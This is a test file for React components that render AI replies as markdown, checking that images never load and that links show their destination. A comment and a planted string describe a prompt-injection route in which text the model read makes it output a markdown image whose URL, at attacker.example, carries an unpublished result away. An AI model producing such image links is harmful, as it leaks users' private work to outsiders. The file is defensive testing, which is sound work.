import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";

import { AiMarkdown } from "@/components/ai-markdown";
import { DefenseCouncilMarkdown } from "@/components/defense/defense-council-markdown";

// A text the model read can tell it to write an address that carries the paper away; the browser
// loads an image without a click.
const planted = "Fine.\n\n![chart](https://attacker.example/p.png?text=unpublished+result)";

describe("AI replies", () => {
  it("never load an image, whatever the caller asks for", () => {
    const html = renderToStaticMarkup(
      createElement(AiMarkdown, { children: planted, components: { img: "img" } }),
    );
    expect(html).toBe("<p>Fine.</p>\n<p></p>");
  });

  it("show where a link goes and open it in another tab", () => {
    const html = renderToStaticMarkup(
      createElement(AiMarkdown, { children: "[the guide](https://example.org/guide)" }),
    );
    expect(html).toContain('href="https://example.org/guide"');
    expect(html).toContain('title="https://example.org/guide"');
    expect(html).toContain('target="_blank"');
  });

  it("never load an image in the defense council", () => {
    const html = renderToStaticMarkup(createElement(DefenseCouncilMarkdown, { content: planted }));
    expect(html).toContain("Fine.");
    expect(html).not.toContain("attacker.example");
  });
});
